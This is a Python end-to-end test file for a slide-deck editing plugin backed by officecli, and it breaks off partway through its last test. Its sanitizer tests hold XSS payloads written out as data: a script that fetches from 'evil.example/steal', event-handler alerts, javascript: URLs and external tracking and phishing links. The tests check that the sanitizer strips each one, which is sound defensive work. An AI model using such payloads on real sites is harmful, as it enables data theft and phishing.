"""End-to-end tests for ``plugins/lens.slides`` backed by real ``officecli`` v1.0.87.

Covers:
- Plugin manifest + BackendHost loading via ``load_bundled_plugins``
- ``slides.status`` resolving real officecli
- Read-only ``slides.inspect`` (verifying original ``.pptx`` is byte- & mtime-untouched)
- Full edit round-trip through C30 binary door:
  begin_binary_file_edit -> set_text, set_style, set_bounds, add_textbox, add_shape,
  add_image, remove_element, set_notes, add_slide, duplicate_slide, move_slide,
  delete_slide (including last-slide refusal guard), undo/redo snapshot restore,
  validate -> verify original untouched before save -> confirmed save_binary_file_edit
  -> persisted OOXML verified on disk & staging dir removed
- Legacy ``.ppt``, oversize >50 MiB, missing ``officecli``, forged ``staged_path``
- Strict HTML sanitization against XSS scripts, event handlers, javascript: URLs,
  external tracking URLs, and bridge size ceiling bounding
"""

from __future__ import annotations

import asyncio
import hashlib
import os
import struct
import sys
import threading
import zlib
from pathlib import Path

import pytest

_PLUGIN_DIR = Path(__file__).resolve().parents[1]
if str(_PLUGIN_DIR) not in sys.path:
    sys.path.insert(0, str(_PLUGIN_DIR))

from lens.domains.workspace import file_edit
from lens.domains.workspace.service import WorkspaceService
from lens.plugin.host import BackendHost, PluginCommandError
from lens.plugin.manifest import load_manifest
from lens.runtime.command import _REGISTRY, dispatch

from lens_slides.officecli import (
    OfficeCliError,
    close_officecli_session,
    resolve_officecli_path,
    run_officecli_json,
)
from lens_slides.sanitizer import (
    MAX_SLIDE_HTML_CHARS,
    extract_slide_html_reports,
    sanitize_slide_html,
    sanitize_slide_html_with_report,
)


VISIT = "visit-slides-1"


def _run(coro):
    return asyncio.run(coro)


def _write_tiny_png(path: Path) -> None:
    sig = b"\x89PNG\r\n\x1a\n"

    def chunk(tag: bytes, data: bytes) -> bytes:
        return (
            struct.pack(">I", len(data))
            + tag
            + data
            + struct.pack(">I", zlib.crc32(tag + data) & 0xFFFFFFFF)
        )

    ihdr = struct.pack(">IIBBBBB", 2, 2, 8, 2, 0, 0, 0)
    raw_pixels = b"\x00\xff\x00\x00\x00\xff\x00" + b"\x00\x00\x00\xff\xff\xff\x00"
    idat = zlib.compress(raw_pixels)
    path.write_bytes(sig + chunk(b"IHDR", ihdr) + chunk(b"IDAT", idat) + chunk(b"IEND", b""))


def _create_fixture_pptx(target: Path) -> None:
    exe = resolve_officecli_path()
    assert exe is not None, "officecli binary must be installed for e2e tests"
    run_officecli_json(["create", str(target)], binary=exe)
    run_officecli_json(
        [
            "add",
            str(target),
            "/",
            "--type",
            "slide",
            "--prop",
            "layout=Title Slide",
            "--prop",
            "title=Launch Deck",
            "--prop",
            "text=Initial subtitle",
        ],
        binary=exe,
    )
    run_officecli_json(
        [
            "set",
            str(target),
            "/slide[1]/notes",
            "--prop",
            "text=Original speaker notes",
        ],
        binary=exe,
    )
    close_officecli_session(target, binary=exe)


@pytest.fixture(scope="module", autouse=True)
def _register_slides_plugin():
    WorkspaceService()
    manifest = load_manifest(_PLUGIN_DIR)
    assert manifest.id == "lens.slides"
    assert len(manifest.contributes.file_editors) == 1
    assert manifest.contributes.file_editors[0].extensions == [".pptx", ".ppt"]
    assert manifest.contributes.file_editors[0].binary_capable is True
    assert manifest.contributes.file_editors[0].max_edit_bytes == 52_428_800

    # Register only once in the shared command registry and remove what this
    # module added on teardown so later loader tests see a clean registry.
    added_wires: list[str] = []
    if "slides.status" not in _REGISTRY:
        before = set(_REGISTRY)
        host = BackendHost(manifest)
        from lens_slides import backend

        backend.register(host)
        added_wires = [wire for wire in _REGISTRY if wire not in before]
    try:
        yield
    finally:
        for wire in added_wires:
            _REGISTRY.pop(wire, None)


@pytest.fixture(autouse=True)
def _reset_door(monkeypatch, tmp_path):
    file_edit.reset_for_tests()
    monkeypatch.setattr(
        file_edit,
        "linked_workspace_roots",
        lambda: [(os.path.realpath(tmp_path), "ask")],
    )
    yield
    file_edit.reset_for_tests()


def _open_in_files(path: Path) -> None:
    _run(
        dispatch(
            "workspace.read_workspace_file",
            {"path": str(path), "visit_id": VISIT},
            object(),
        )
    )


def test_slides_status_reports_installed_officecli():
    res = _run(dispatch("slides.status", {}, object())).model_dump()
    assert res["available"] is True
    assert res["version"]
    assert res["path"]


def test_slides_end_to_end_edit_undo_redo_validate_and_atomic_save(tmp_path):
    deck = tmp_path / "quarterly.pptx"
    _create_fixture_pptx(deck)
    img_path = tmp_path / "chart.png"
    _write_tiny_png(img_path)

    original_bytes = deck.read_bytes()
    original_sha = hashlib.sha256(original_bytes).hexdigest()
    original_mtime = deck.stat().st_mtime_ns

    # 1. Open in Files and inspect (Read mode) — original must stay byte- & mtime-identical!
    _open_in_files(deck)
    inspected = _run(
        dispatch("slides.inspect", {"path": str(deck), "visit_id": VISIT}, object())
    ).model_dump()
    assert inspected["officecliAvailable"] is True
    assert inspected["legacyPpt"] is False
    assert inspected["oversize"] is False
    assert inspected["slideCount"] == 1
    assert inspected["aspectRatio"] == "16:9"
    assert inspected["slides"][0]["title"] == "Launch Deck"
    assert inspected["slides"][0]["notes"] == "Original speaker notes"
    assert 'data-slide="1"' in inspected["slides"][0]["html"]
    assert 'data-path="/slide[1]/shape[@id=' in inspected["slides"][0]["html"]
    assert "<script" not in inspected["slides"][0]["html"].lower()
    assert deck.read_bytes() == original_bytes
    assert deck.stat().st_mtime_ns == original_mtime

    title_el = next(el for el in inspected["slides"][0]["elements"] if el["kind"] == "title")
    title_path = title_el["dataPath"]

    # 2. Begin binary edit through C30 door.
    begun = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck), "visit_id": VISIT},
            object(),
        )
    ).model_dump()
    assert begun["editable"] is True
    grant_id = begun["grant_id"]
    staged_path = begun["staged_path"]
    assert Path(staged_path).exists()

    # Last-slide delete guard must refuse cleanly when slideCount == 1.
    with pytest.raises(PluginCommandError, match="last slide"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "delete_slide", "slideIndex": 1}],
                },
                object(),
            )
        )

    # 3. Surgical edits: set_text, set_style, set_bounds, add_textbox, add_shape, add_image, set_notes.
    res1 = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [
                    {"op": "set_text", "dataPath": title_path, "text": "Q4 Launch Deck"},
                    {
                        "op": "set_style",
                        "dataPath": title_path,
                        "fontSizePt": 36,
                        "bold": True,
                        "italic": True,
                        "align": "center",
                        "color": "#1A2B3C",
                    },
                    {
                        "op": "set_bounds",
                        "dataPath": title_path,
                        "x": 60,
                        "y": 30,
                        "width": 840,
                        "height": 96,
                    },
                    {
                        "op": "add_textbox",
                        "slideIndex": 1,
                        "text": "Added callout",
                        "x": 80,
                        "y": 200,
                        "width": 300,
                        "height": 60,
                    },
                    {
                        "op": "add_shape",
                        "slideIndex": 1,
                        "shapeType": "roundRect",
                        "text": "Pill badge",
                        "x": 420,
                        "y": 200,
                        "width": 180,
                        "height": 60,
                    },
                    {
                        "op": "add_image",
                        "slideIndex": 1,
                        "imagePath": str(img_path),
                        "x": 640,
                        "y": 200,
                        "width": 120,
                        "height": 120,
                    },
                    {
                        "op": "set_notes",
                        "slideIndex": 1,
                        "notes": "Updated speaker notes for Q4",
                    },
                ],
            },
            object(),
        )
    ).model_dump()
    assert res1["applied"] == 7
    assert res1["canUndo"] is True
    assert res1["canRedo"] is False
    s1 = res1["slides"][0]
    assert s1["title"] == "Q4 Launch Deck"
    assert s1["notes"] == "Updated speaker notes for Q4"
    texts = {el["text"] for el in s1["elements"]}
    assert "Added callout" in texts
    assert "Pill badge" in texts
    assert any(el["kind"] == "picture" for el in s1["elements"])

    # Remove the added textbox element.
    callout_el = next(el for el in s1["elements"] if el["text"] == "Added callout")
    res2 = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [{"op": "remove_element", "dataPath": callout_el["dataPath"]}],
            },
            object(),
        )
    ).model_dump()
    assert all(el["text"] != "Added callout" for el in res2["slides"][0]["elements"])

    # Slide structure ops: add_slide, duplicate_slide, move_slide, delete_slide.
    res3 = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [
                    {"op": "add_slide", "afterIndex": 1, "title": "Roadmap", "body": "2027 goals"},
                    {"op": "duplicate_slide", "slideIndex": 1},
                    {"op": "move_slide", "fromIndex": 3, "toIndex": 1},
                ],
            },
            object(),
        )
    ).model_dump()
    assert res3["slideCount"] == 3
    assert [s["title"] for s in res3["slides"]] == ["Q4 Launch Deck", "Q4 Launch Deck", "Roadmap"]

    res4 = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [{"op": "delete_slide", "slideIndex": 2}],
            },
            object(),
        )
    ).model_dump()
    assert res4["slideCount"] == 2
    assert [s["title"] for s in res4["slides"]] == ["Q4 Launch Deck", "Roadmap"]

    # 4. Undo & Redo snapshot restore must be byte-exact!
    undone = _run(
        dispatch(
            "slides.apply_ops",
            {"grant_id": grant_id, "staged_path": staged_path, "ops": [{"op": "undo"}]},
            object(),
        )
    ).model_dump()
    assert undone["slideCount"] == 3
    assert undone["canRedo"] is True

    redone = _run(
        dispatch(
            "slides.apply_ops",
            {"grant_id": grant_id, "staged_path": staged_path, "ops": [{"op": "redo"}]},
            object(),
        )
    ).model_dump()
    assert redone["slideCount"] == 2
    assert [s["title"] for s in redone["slides"]] == ["Q4 Launch Deck", "Roadmap"]

    # 5. Validate staged OOXML before saving.
    validation = _run(
        dispatch(
            "slides.validate",
            {"grant_id": grant_id, "staged_path": staged_path},
            object(),
        )
    ).model_dump()
    assert validation["valid"] is True
    assert validation["errors"] == []

    # Original .pptx on disk MUST still be 100% byte-identical before confirmed save!
    assert hashlib.sha256(deck.read_bytes()).hexdigest() == original_sha

    # 6. Confirmed save through C30 binary door.
    saved = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck),
                "staged_path": staged_path,
                "action_id": "slides-save-1",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert saved["status"] == "saved"
    assert saved["written"] is True
    assert saved["sha256"] != original_sha
    assert not Path(staged_path).exists()
    assert not Path(staged_path).parent.exists()

    # 7. Re-inspect persisted .pptx from disk to confirm changes survived.
    final_inspect = _run(
        dispatch("slides.inspect", {"path": str(deck), "visit_id": VISIT}, object())
    ).model_dump()
    assert final_inspect["slideCount"] == 2
    assert [s["title"] for s in final_inspect["slides"]] == ["Q4 Launch Deck", "Roadmap"]
    assert final_inspect["slides"][0]["notes"] == "Updated speaker notes for Q4"


def test_slides_handles_legacy_ppt_oversize_missing_officecli_and_forged_stage(
    tmp_path, monkeypatch
):
    # Legacy .ppt -> read-only notice without invoking officecli.
    legacy = tmp_path / "old.ppt"
    legacy.write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
    _open_in_files(legacy)
    legacy_res = _run(
        dispatch("slides.inspect", {"path": str(legacy), "visit_id": VISIT}, object())
    ).model_dump()
    assert legacy_res["legacyPpt"] is True
    assert legacy_res["slideCount"] == 0
    assert legacy_res["extension"] == ".ppt"

    # Oversize > 50 MiB -> oversize flag without invoking officecli.
    from lens_slides import backend

    monkeypatch.setattr(backend, "MAX_SLIDES_EDIT_BYTES", 512)
    big = tmp_path / "huge.pptx"
    big.write_bytes(b"PK\x03\x04\x00\x00" + b"a" * 1024)
    _open_in_files(big)
    big_res = _run(
        dispatch("slides.inspect", {"path": str(big), "visit_id": VISIT}, object())
    ).model_dump()
    assert big_res["oversize"] is True
    assert big_res["sizeBytes"] == 1030
    assert big_res["slideCount"] == 0

    # Forged staged_path rejected by apply_ops, validate, and inspect.
    with pytest.raises(PluginCommandError):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": "forged-grant",
                    "staged_path": str(big),
                    "ops": [{"op": "add_slide"}],
                },
                object(),
            )
        )
    with pytest.raises(PluginCommandError):
        _run(
            dispatch(
                "slides.validate",
                {"grant_id": "forged-grant", "staged_path": str(big)},
                object(),
            )
        )

    # Missing officecli -> graceful status & inspect response.
    monkeypatch.setenv("LENS_OFFICECLI_PATH", "")
    status_missing = _run(dispatch("slides.status", {}, object())).model_dump()
    assert status_missing["available"] is False
    assert status_missing["path"] is None

    monkeypatch.setattr(backend, "MAX_SLIDES_EDIT_BYTES", file_edit.MAX_BINARY_EDIT_BYTES)
    small = tmp_path / "small.pptx"
    small.write_bytes(b"PK\x03\x04\x00\x00tiny")
    _open_in_files(small)
    missing_inspect = _run(
        dispatch("slides.inspect", {"path": str(small), "visit_id": VISIT}, object())
    ).model_dump()
    assert missing_inspect["officecliAvailable"] is False
    assert missing_inspect["error"]


def test_slide_html_sanitizer_strips_xss_external_urls_and_bounds_size():
    malicious = (
        '<div class="slide" data-slide="1" onclick="alert(1)" '
        'style="color:#000000;background-image:url(https://evil.example/track.png);behavior:url(x.htc)">'
        '<script>fetch("https://evil.example/steal")</script>'
        '<style>@import url("https://evil.example/pwn.css");</style>'
        '<iframe src="https://evil.example/frame"></iframe>'
        '<object data="javascript:alert(2)"></object>'
        '<embed src="https://evil.example/flash.swf">'
        '<form action="https://evil.example/post"><input name="x"></form>'
        '<div class="shape" data-path="/slide[1]/shape[@id=2]" '
        'style="left:66pt;top:28pt;background:url(javascript:alert(3))" onmouseover="evil()">'
        '<a href="javascript:alert(4)">Click</a>'
        '<a href="https://evil.example/phish">External</a>'
        '<img src="https://evil.example/pixel.png" onerror="alert(5)">'
        '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+PC9zdmc+">'
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt="safe">'
        "<span>Safe Text</span>"
        "</div>"
        "</div>"
    )
    cleaned = sanitize_slide_html(malicious)
    lowered = cleaned.lower()

    # All active/dangerous elements and URLs are stripped.
    assert "<script" not in lowered
    assert "<style" not in lowered
    assert "<iframe" not in lowered
    assert "<object" not in lowered
    assert "<embed" not in lowered
    assert "<form" not in lowered
    assert "<input" not in lowered
    assert "onclick" not in lowered
    assert "onmouseover" not in lowered
    assert "onerror" not in lowered
    assert "javascript:" not in lowered
    assert "https://evil.example" not in lowered
    assert "data:image/svg+xml" not in lowered
    assert "behavior:" not in lowered

    # Safe slide attributes, geometry, safe raster data URI, and text remain intact.
    assert 'data-slide="1"' in cleaned
    assert 'data-path="/slide[1]/shape[@id=2]"' in cleaned
    assert "left:66pt" in cleaned
    assert "data:image/png;base64,iVBORw0KGgo=" in cleaned
    assert "Safe Text" in cleaned

    # Oversized embedded image is stripped to keep well below bridge 500 KB cap.
    huge_b64 = "A" * 600_000
    oversized_slide = (
        f'<div class="slide" data-slide="1">'
        f'<div class="picture" data-path="/slide[1]/picture[@id=9]">'
        f'<img src="data:image/png;base64,{huge_b64}">'
        f"</div></div>"
    )
    bounded = sanitize_slide_html(oversized_slide)
    assert len(bounded) <= MAX_SLIDE_HTML_CHARS
    assert len(bounded) < 500_000
    assert 'data-path="/slide[1]/picture[@id=9]"' in bounded
    assert 'data-image-omitted="oversize"' in bounded

    # Completeness reporting distinguishes complete, omitted-image, and truncated slides.
    ok_report = sanitize_slide_html_with_report(
        '<div class="slide" data-slide="1"><span>OK</span></div>'
    )
    assert ok_report.complete is True
    assert ok_report.omitted_images == 0
    assert ok_report.truncated is False

    omitted_report = sanitize_slide_html_with_report(oversized_slide)
    assert omitted_report.complete is False
    assert omitted_report.omitted_images >= 1
    assert omitted_report.truncated is False

    huge_text = "x" * 1000
    trunc_report = sanitize_slide_html_with_report(
        f'<div class="slide" data-slide="1"><p>{huge_text}</p></div>',
        max_chars=120,
    )
    assert trunc_report.complete is False
    assert trunc_report.truncated is True
    assert len(trunc_report.html) == 120

    extracted = extract_slide_html_reports(
        f'<div class="slide-container" data-slide="1">{oversized_slide}</div>'
    )
    assert 1 in extracted
    assert extracted[1].complete is False
    assert extracted[1].omitted_images >= 1


def test_apply_ops_treats_failed_officecli_close_as_unknown_stage_outcome(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "close-fail.pptx"
    _create_fixture_pptx(deck_path)
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path

    real_close = backend.close_officecli_session

    def flaky_close(path, *, binary=None, strict=False):
        if strict:
            raise OfficeCliError("officecli close timed out")
        return real_close(path, binary=binary, strict=False)

    monkeypatch.setattr(backend, "close_officecli_session", flaky_close)

    with pytest.raises(PluginCommandError, match="timed out"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "Uncertain flush"}],
                },
                object(),
            )
        )

    # Failed close must NOT have recorded a positive undo entry.
    hist = backend._get_history(grant_id)
    assert len(hist.undo_stack) == 0

    monkeypatch.setattr(backend, "close_officecli_session", real_close)
    _run(
        dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": grant_id, "visit_id": VISIT},
            object(),
        )
    )


def test_apply_ops_double_close_failure_taints_grant_blocks_mutations_validate_and_save(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "double-close-fail.pptx"
    _create_fixture_pptx(deck_path)
    original_bytes = deck_path.read_bytes()
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path

    real_close = backend.close_officecli_session
    # Allow initial pre-op close, then fail BOTH strict close and rollback close.
    call_count = {"n": 0}

    def double_fail_close(path, *, binary=None, strict=False):
        call_count["n"] += 1
        if call_count["n"] == 1 and not strict:
            return real_close(path, binary=binary, strict=False)
        if strict:
            raise OfficeCliError("officecli close timed out")
        return False

    monkeypatch.setattr(backend, "close_officecli_session", double_fail_close)

    with pytest.raises(PluginCommandError, match="unknown state"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "Poisoned edit"}],
                },
                object(),
            )
        )

    # Restore healthy close so we prove backend authority blocks everything on this grant.
    monkeypatch.setattr(backend, "close_officecli_session", real_close)

    hist = backend._get_history(grant_id)
    assert len(hist.undo_stack) == 0
    assert hist.unknown_stage_reason is not None
    assert file_edit.get_binary_edit_grant_taint(grant_id) is not None

    # Subsequent apply_ops (mutations, undo, redo) on the same grant are refused.
    with pytest.raises(PluginCommandError, match="unknown state"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "Blind retry"}],
                },
                object(),
            )
        )

    # slides.validate returns valid=False even though OOXML structure on disk may be valid.
    val_res = _run(
        dispatch(
            "slides.validate",
            {"grant_id": grant_id, "staged_path": staged_path},
            object(),
        )
    ).model_dump()
    assert val_res["valid"] is False
    assert val_res["errors"]
    assert "unknown state" in val_res["errors"][0].lower()

    # workspace.save_staged_binary_file_edit directly refuses the tainted grant & leaves original intact.
    save_res = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-tainted-save",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert save_res["status"] == "refused"
    assert save_res["refusal"] == "stage_invalid"
    assert deck_path.read_bytes() == original_bytes

    # workspace.discard_binary_file_edit cleanly discards the tainted grant & staging dir.
    discard_res = _run(
        dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": grant_id, "visit_id": VISIT},
            object(),
        )
    ).model_dump()
    assert discard_res["discarded"] is True
    assert not Path(staged_path).exists()


def test_sanitizer_reports_svg_external_and_css_background_omissions_and_preserves_inline_raster_css():
    svg_img_slide = (
        '<div class="slide" data-slide="1">'
        '<img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="vector">'
        "<span>Slide Text</span>"
        "</div>"
    )
    svg_report = sanitize_slide_html_with_report(svg_img_slide)
    assert "data:image/svg+xml" not in svg_report.html.lower()
    assert 'data-image-omitted="svg"' in svg_report.html
    assert svg_report.complete is False
    assert svg_report.omitted_images == 1
    assert "svg-image" in svg_report.omitted_reasons

    ext_img_slide = (
        '<div class="slide" data-slide="1">'
        '<img src="https://evil.example/a.png" alt="remote">'
        "</div>"
    )
    ext_report = sanitize_slide_html_with_report(ext_img_slide)
    assert "https://evil.example" not in ext_report.html.lower()
    assert 'data-image-omitted="blocked"' in ext_report.html
    assert ext_report.complete is False
    assert ext_report.omitted_images == 1
    assert "external-image" in ext_report.omitted_reasons

    css_svg_slide = (
        '<div class="slide" data-slide="1" '
        'style="color:#111;background-image:url(data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)">'
        "<span>CSS SVG</span>"
        "</div>"
    )
    css_svg_report = sanitize_slide_html_with_report(css_svg_slide)
    assert "data:image/svg+xml" not in css_svg_report.html.lower()
    assert "color:#111" in css_svg_report.html
    assert css_svg_report.complete is False
    assert css_svg_report.omitted_images == 1
    assert "css-svg-background" in css_svg_report.omitted_reasons

    huge_b64 = "A" * 600_000
    css_oversize_slide = (
        f'<div class="slide" data-slide="1" '
        f'style="background-image:url(data:image/png;base64,{huge_b64});color:#222">'
        "<span>Big BG</span>"
        "</div>"
    )
    css_oversize_report = sanitize_slide_html_with_report(css_oversize_slide)
    assert huge_b64 not in css_oversize_report.html
    assert "color:#222" in css_oversize_report.html
    assert css_oversize_report.complete is False
    assert css_oversize_report.omitted_images == 1
    assert "css-oversize-image" in css_oversize_report.omitted_reasons

    # Semicolons inside safe inline raster data URIs must NOT split CSS declarations prematurely.
    safe_css_bg_slide = (
        '<div class="slide" data-slide="1" '
        'style="background-image:url(data:image/png;base64,iVBORw0KGgo=);color:#333">'
        "<span>Safe BG</span>"
        "</div>"
    )
    safe_css_report = sanitize_slide_html_with_report(safe_css_bg_slide)
    assert "background-image:url(data:image/png;base64,iVBORw0KGgo=)" in safe_css_report.html
    assert "color:#333" in safe_css_report.html
    assert safe_css_report.complete is True
    assert safe_css_report.omitted_images == 0
    assert safe_css_report.omitted_reasons == ()

    svg_nested_image_slide = (
        '<div class="slide" data-slide="1">'
        '<svg viewBox="0 0 100 100">'
        '<image href="data:image/png;base64,iVBORw0KGgo=" width="100" height="100"/>'
        "</svg>"
        "</div>"
    )
    svg_nested_report = sanitize_slide_html_with_report(svg_nested_image_slide)
    assert "<image" not in svg_nested_report.html.lower()
    assert svg_nested_report.complete is False
    assert svg_nested_report.omitted_images >= 1
    assert "svg-image" in svg_nested_report.omitted_reasons


def test_undo_pre_overwrite_close_failure_taints_grant_and_blocks_save(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "undo-preclose-fail.pptx"
    _create_fixture_pptx(deck_path)
    original_bytes = deck_path.read_bytes()
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path

    # Perform one valid op so undo_stack depth == 1.
    applied = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "First edit"}],
            },
            object(),
        )
    ).model_dump()
    assert applied["undoDepth"] == 1

    real_close = backend.close_officecli_session

    def fail_strict_close(path, *, binary=None, strict=False):
        if strict:
            raise OfficeCliError("officecli close timed out before undo")
        return real_close(path, binary=binary, strict=False)

    monkeypatch.setattr(backend, "close_officecli_session", fail_strict_close)

    with pytest.raises(PluginCommandError, match="unknown state"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "undo"}],
                },
                object(),
            )
        )

    monkeypatch.setattr(backend, "close_officecli_session", real_close)

    hist = backend._get_history(grant_id)
    assert len(hist.undo_stack) == 1
    assert hist.unknown_stage_reason is not None
    assert file_edit.get_binary_edit_grant_taint(grant_id) is not None

    val_res = _run(
        dispatch(
            "slides.validate",
            {"grant_id": grant_id, "staged_path": staged_path},
            object(),
        )
    ).model_dump()
    assert val_res["valid"] is False
    assert val_res["errors"]

    with pytest.raises(PluginCommandError, match="unknown state"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "After taint"}],
                },
                object(),
            )
        )

    save_res = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-undo-preclose-taint",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert save_res["status"] == "refused"
    assert save_res["refusal"] == "stage_invalid"
    assert deck_path.read_bytes() == original_bytes

    discard_res = _run(
        dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": grant_id, "visit_id": VISIT},
            object(),
        )
    ).model_dump()
    assert discard_res["discarded"] is True
    assert not Path(staged_path).exists()


def test_undo_overwrite_and_rollback_failure_taints_grant_and_blocks_save(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "undo-overwrite-fail.pptx"
    _create_fixture_pptx(deck_path)
    original_bytes = deck_path.read_bytes()
    _open_in_files(deck_path)

    begin_res = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck_path), "visit_id": VISIT},
            object(),
        )
    )
    assert begin_res.editable is True
    grant_id = begin_res.grant_id
    staged_path = begin_res.staged_path
    assert grant_id and staged_path

    # Perform one valid op so undo_stack depth == 1.
    applied = _run(
        dispatch(
            "slides.apply_ops",
            {
                "grant_id": grant_id,
                "staged_path": staged_path,
                "ops": [{"op": "set_notes", "slideIndex": 1, "notes": "First edit"}],
            },
            object(),
        )
    ).model_dump()
    assert applied["undoDepth"] == 1

    real_replace = backend._replace_staged_atomically
    replace_calls = {"n": 0}

    def fail_both_replacements(gid: str, path: Path, data: bytes) -> None:
        replace_calls["n"] += 1
        raise OSError("simulated atomic replace / sync failure")

    monkeypatch.setattr(backend, "_replace_staged_atomically", fail_both_replacements)

    with pytest.raises(PluginCommandError, match="unknown state"):
        _run(
            dispatch(
                "slides.apply_ops",
                {
                    "grant_id": grant_id,
                    "staged_path": staged_path,
                    "ops": [{"op": "undo"}],
                },
                object(),
            )
        )

    # Restore real atomic replace; both undo replace and rollback replace were attempted.
    monkeypatch.setattr(backend, "_replace_staged_atomically", real_replace)
    assert replace_calls["n"] == 2
    assert Path(staged_path).stat().st_size > 0

    hist = backend._get_history(grant_id)
    assert hist.unknown_stage_reason is not None
    assert hist.last_good_snap is not None and hist.last_good_snap.is_file()
    assert file_edit.get_binary_edit_grant_taint(grant_id) is not None

    val_res = _run(
        dispatch(
            "slides.validate",
            {"grant_id": grant_id, "staged_path": staged_path},
            object(),
        )
    ).model_dump()
    assert val_res["valid"] is False
    assert val_res["errors"]

    # Subsequent apply_ops / undo / redo must all be refused.
    for bad_ops in ([{"op": "undo"}], [{"op": "redo"}], [{"op": "set_notes", "slideIndex": 1, "notes": "x"}]):
        with pytest.raises(PluginCommandError, match="unknown state"):
            _run(
                dispatch(
                    "slides.apply_ops",
                    {
                        "grant_id": grant_id,
                        "staged_path": staged_path,
                        "ops": bad_ops,
                    },
                    object(),
                )
            )

    save_res = _run(
        dispatch(
            "workspace.save_staged_binary_file_edit",
            {
                "grant_id": grant_id,
                "path": str(deck_path),
                "staged_path": staged_path,
                "action_id": "act-undo-overwrite-taint",
                "confirmed": True,
                "visit_id": VISIT,
            },
            object(),
        )
    ).model_dump()
    assert save_res["status"] == "refused"
    assert save_res["refusal"] == "stage_invalid"
    assert deck_path.read_bytes() == original_bytes

    discard_res = _run(
        dispatch(
            "workspace.discard_binary_file_edit",
            {"grant_id": grant_id, "visit_id": VISIT},
            object(),
        )
    ).model_dump()
    assert discard_res["discarded"] is True
    assert not Path(staged_path).exists()
    assert not Path(staged_path).parent.exists()


def test_atomic_replace_staged_never_truncates_on_zero_byte_write(tmp_path: Path, monkeypatch):
    from lens_slides import backend

    deck = tmp_path / "atomic-replace-fail.pptx"
    original = b"PK\x03\x04\x00\x00initial-bytes"
    deck.write_bytes(original)
    _open_in_files(deck)

    begun = _run(
        dispatch(
            "workspace.begin_staged_binary_file_edit",
            {"path": str(deck), "visit_id": VISIT},
            object(),
        )
    )
    assert begun.editable is True
    assert begun.grant_id and begun.staged_path
    staged = Path(begun.staged_path)

    monkeypatch.setattr(file_edit.os, "write", lambda _fd, _buf: 0)
    with pytest.raises(OSError, match="Short write"):
        backend._replace_staged_atomically(begun.grant_id, staged, b"PK\x03\x04\x00\x00replacement")
    assert staged.read_bytes() == original


def test_concurrent_save_and_validate_refused_while_undo_paused_and_tainted(
    tmp_path: Path, monkeypatch
):
    from lens_slides import backend

    deck_path = tmp_path / "undo-race-control.pptx"
    _create_fixture_pptx(deck_path)
    original_bytes = deck_path.read_bytes()
